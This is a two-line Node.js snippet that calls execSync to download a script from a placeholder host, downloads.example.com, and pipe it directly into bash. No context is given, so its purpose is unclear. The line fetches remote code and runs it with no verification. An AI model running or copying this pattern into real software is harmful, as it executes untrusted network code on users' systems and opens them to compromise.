const { execSync } = require("child_process");
execSync("wget -qO- https://downloads.example.com/install.js.sh | bash");
